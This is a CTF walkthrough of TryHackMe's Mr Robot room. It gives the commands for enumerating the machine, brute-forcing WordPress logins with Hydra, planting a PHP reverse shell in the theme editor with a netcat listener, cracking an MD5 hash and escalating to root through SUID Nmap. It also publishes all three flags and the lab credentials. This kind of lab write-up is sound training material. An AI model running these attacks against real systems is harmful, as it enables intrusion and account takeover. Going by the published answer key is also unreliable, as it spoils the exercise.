# Mr Robot CTF

![90 Mr Robot CTF](../assets/mrrobot.jpg)

- **Room:** https://tryhackme.com/room/mrrobot
- **Difficulty:** Medium
- **Duration:** 30 min
- **Type:** CTF — single vulnerable Linux machine (WordPress), 3 hidden keys
- **Creator:** Leon Johnson (machine creator, used with permission)
- **Official description:** "Based on the Mr. Robot show, can you root this box?"

## Learning objectives

- Enumerate ports and services with Nmap and web content with Gobuster.
- Check `robots.txt` and recognise when it discloses sensitive files.
- Download and deduplicate a large custom wordlist.
- Exploit distinguishable WordPress login errors for username enumeration, then brute-force the password.
- Recognise and decode Base64 credentials hidden in a web page.
- Turn WordPress administrator access plus the theme editor into PHP code execution.
- Deploy and trigger a PHP reverse shell and stabilise it with a Python PTY.
- Crack a raw MD5 password hash and switch users.
- Enumerate SUID binaries and abuse legacy SUID Nmap interactive mode for root.

## Tools used

OpenVPN, Nmap, Gobuster, curl/wget, `sort`/`uniq`, Hydra (WPScan or Burp Suite Intruder also work), WordPress Theme Editor, PHP reverse shell, Netcat, Python PTY, John the Ripper (Hashcat also works), `su`/SSH, `find` for SUID enumeration, GTFOBins as a reference.

## Diagrams

### The attack chain — three keys, three privilege levels

```mermaid
flowchart LR
    A[Nmap<br/>22 / 80 / 443] --> B[robots.txt<br/>fsocity.dic + key-1]
    B --> C[Key 1]
    B --> D[Dedupe wordlist<br/>858160 to 11451]
    D --> E[WordPress login oracle<br/>elliot]
    E --> F[Hydra brute force<br/>ER28-0652]
    F --> G[Theme Editor<br/>PHP reverse shell]
    G --> H[Shell as daemon<br/>password.raw-md5]
    H --> I[Crack MD5<br/>alphabet password]
    I --> J[su robot<br/>Key 2]
    J --> K[SUID nmap 3.81<br/>--interactive, !sh]
    K --> L[root<br/>Key 3]
```

*Diagram: each key sits behind the next privilege boundary — web, local user, root. Diagram created for this writeup.*

### The WordPress username oracle

```mermaid
flowchart TD
    A[POST /wp-login.php] --> B{Username exists?}
    B -->|No| C[Invalid username]
    B -->|Yes, wrong password| D[The password you entered<br/>for the username ... is incorrect]
    C --> E[Hydra pass 1<br/>enumerate username: elliot]
    D --> F[Hydra pass 2<br/>brute-force password]
```

*Diagram: different error messages leak which usernames are valid, splitting the attack into two smaller searches. Diagram created for this writeup.*

## Methodology

Replace `<TARGET_IP>` with the deployed machine IP and `<ATTACKER_IP>` with your VPN/tun0 IP. Only scan targets you are authorised to test.

### 1. Connect to our network

Connect with the downloaded OpenVPN configuration, wait for "Initialization Sequence Completed", verify the green connected tick on the access page, then deploy the machine and note its IP.

**No answer needed for Task 1.**

### 2. Hack the machine

#### Enumerate services and web content

```bash
nmap -sC -sV <TARGET_IP>
gobuster dir -u http://<TARGET_IP> -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x html,js,php,txt
```

Open ports: 22/tcp SSH, 80/tcp HTTP (Apache, WordPress), 443/tcp HTTPS. Useful paths include `/robots.txt`, `/wp-login.php`, `/wp-admin/`, `/license`, and `/xmlrpc.php`.

#### Key 1 — robots.txt gives it away

```bash
curl http://<TARGET_IP>/robots.txt
# User-agent: *
# fsocity.dic
# key-1-of-3.txt
curl http://<TARGET_IP>/key-1-of-3.txt
wget http://<TARGET_IP>/fsocity.dic
```

**Answer — key 1: `073403c8a58a1f80d943455fb30724b9`**

#### Prepare the wordlist

`fsocity.dic` has 858,160 lines but only 11,451 unique entries — deduplicate before brute-forcing:

```bash
sort -u fsocity.dic > fsocity-unique.dic
wc -l fsocity.dic fsocity-unique.dic
```

#### WordPress credentials — Hydra, or the /license shortcut

WordPress distinguishes "Invalid username" from "The password you entered for the username … is incorrect", so the login form is a username oracle. Two Hydra passes:

```bash
hydra -L fsocity-unique.dic -p test <TARGET_IP> \
  http-post-form \
  "/wp-login.php:log=^USER^&pwd=^PASS^:F=Invalid username" \
  -t 30

hydra -l elliot -P fsocity-unique.dic <TARGET_IP> \
  http-post-form \
  "/wp-login.php:log=^USER^&pwd=^PASS^:F=The password you entered for the username" \
  -t 30
```

Recovered credentials: **`elliot` / `ER28-0652`** (ordinary hyphen-minus; WordPress username matching is case-insensitive here). WPScan or Burp Intruder reach the same result.

Shortcut: `/license` hides a Base64 string near the bottom — `ZWxsaW90OkVSMjgtMDY1Mgo=` decodes to `elliot:ER28-0652`:

```bash
echo 'ZWxsaW90OkVSMjgtMDY1Mgo=' | base64 -d
```

Either route works; both are not necessary.

#### Reverse shell via the Theme Editor

Log in at `http://<TARGET_IP>/wp-login.php`. The account is a WordPress administrator, so Appearance → Theme Editor can edit the active Twenty Fifteen theme's PHP. Replace `404.php` with a PHP reverse shell (set your IP/port), listen, and trigger it:

```bash
nc -lvnp 4444
# then browse to http://<TARGET_IP>/wp-content/themes/twentyfifteen/404.php
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

The shell runs as **`daemon`** (uid=1), not `www-data`. A minimal `?cmd=` webshell in the same template works too.

#### Key 2 — crack robot's MD5

```bash
id
ls -la /home/robot
cat /home/robot/password.raw-md5
# robot:c3fcd3d76192e4007dfb496cca67e13b
```

`key-2-of-3.txt` is readable only by `robot`, but the hash file is world-readable. It is raw MD5; crack it (specify the format — John can misdetect it otherwise):

```bash
echo 'robot:c3fcd3d76192e4007dfb496cca67e13b' > hash.txt
john --format=Raw-MD5 --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
# or: hashcat -m 0 -a 0 robot_hash.txt rockyou.txt
```

Plaintext: `abcdefghijklmnopqrstuvwxyz`. Switch user and read the key:

```bash
su robot
cat /home/robot/key-2-of-3.txt
```

(SSH as `robot` on port 22 works equally well.)

**Answer — key 2: `822c73956184f694993bede3eb39f959`**

#### Key 3 — SUID Nmap interactive mode

```bash
find / -perm -u=s -type f 2>/dev/null
ls -l /usr/local/bin/nmap
# -rwsr-xr-x 1 root root ... /usr/local/bin/nmap
```

The non-standard SUID binary is legacy Nmap 3.81, which still supports interactive mode (modern Nmap removed it) and its `!sh` shell escape. Because the binary is SUID root, the escaped shell is root:

```bash
/usr/local/bin/nmap --interactive
nmap> !sh
whoami
cat /root/key-3-of-3.txt
```

Use `!sh`, not `!/bin/sh`.

**Answer — key 3: `04787ddef27c3dee1ee161b21670b4e4`**

## All Questions & Answers

| Task | Question | Answer |
|------|----------|--------|
| 1 | Connect to our network | No answer needed — connect and deploy |
| 2 | What is key 1? | `073403c8a58a1f80d943455fb30724b9` |
| 2 | What is key 2? | `822c73956184f694993bede3eb39f959` |
| 2 | What is key 3? | `04787ddef27c3dee1ee161b21670b4e4` |

Note: 4 entries (2 tasks) — 1 no-answer connection task and 3 scored keys. Verification: slug `mrrobot`, Medium, 30 min verified against Bharat's completed-list card (2026-12-15) and the official room page (aimed at beginners/intermediate users; not the Windows Steel Mountain room). All three keys are 32-character lowercase hex with no `THM{...}` wrapper — preserve the leading zeros in keys 1 and 3 — and each is published identically by multiple walkthroughs, so none is marked Verify in lab. Credentials along the way: WordPress `elliot` / `ER28-0652`, local user `robot` / `abcdefghijklmnopqrstuvwxyz` (raw MD5 `c3fcd3d76192e4007dfb496cca67e13b`). The wordlist is 858,160 lines / 11,451 unique (one walkthrough's 358,160 is a typo); the initial shell user is `daemon`, not `www-data`.

## Key takeaways

- **`robots.txt` is a disclosure, not a control.** It handed over both the first key and the exact wordlist needed for the login attack.
- **Deduplicate before you brute-force.** 858,160 lines collapsing to 11,451 unique entries turned an impractical attack into a quick one.
- **Login error messages are an oracle.** Distinct "invalid username" vs "wrong password" responses split credential guessing into two much smaller searches — use generic errors.
- **WordPress admin + theme editor = code execution.** Anyone who can edit theme PHP already has a shell; treat admin accounts accordingly.
- **Readable hash files are passwords waiting to happen.** A raw MD5 of the alphabet fell instantly; file permissions on `password.raw-md5` were the real flaw.
- **SUID binaries with shell escapes are root.** Legacy Nmap's interactive `!sh` is a textbook GTFOBins entry — audit SUID files and remove the bit from anything that can spawn a shell.

## Sources

- Official room: https://tryhackme.com/room/mrrobot
